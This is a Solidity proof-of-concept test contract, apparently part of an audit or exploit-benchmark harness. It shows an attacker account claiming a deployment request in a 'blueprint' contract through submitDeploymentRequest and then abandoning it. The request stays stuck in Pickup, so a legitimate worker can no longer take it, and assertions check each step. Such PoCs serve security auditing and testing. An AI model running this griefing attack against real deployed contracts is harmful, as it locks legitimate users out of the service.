// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_397_L02_r1 is ExhibitHarness {
    address internal constant LEGIT = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function _pickupData(bytes32 pid, bytes32 reqId) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId);
    }

    function exploit() internal override {
        _attacker(ATTACKER);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Probe before: a legitimate worker can pick up a fresh deployment request.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createRequest(LEGIT, pid1);
        vm.prank(LEGIT);
        bool okBefore = _probe("workerPickup", address(blueprint), _pickupData(pid1, req1));
        assertTrue(okBefore, "legit pickup before attack should succeed");

        // Fresh request that the attacker will claim and abandon.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createRequest(LEGIT, pid2);

        // Attacker claims the request, becoming the deploy worker.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Confirm the request is now stuck in Pickup with the attacker as worker.
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status should be Pickup");
        assertEq(worker, ATTACKER, "worker should be attacker");

        // Probe after: legitimate worker can no longer pick up this fresh request.
        vm.prank(LEGIT);
        bool okAfter = _probe("workerPickup", address(blueprint), _pickupData(pid2, req2));
        assertFalse(okAfter, "legit pickup after attack should revert");
    }
}
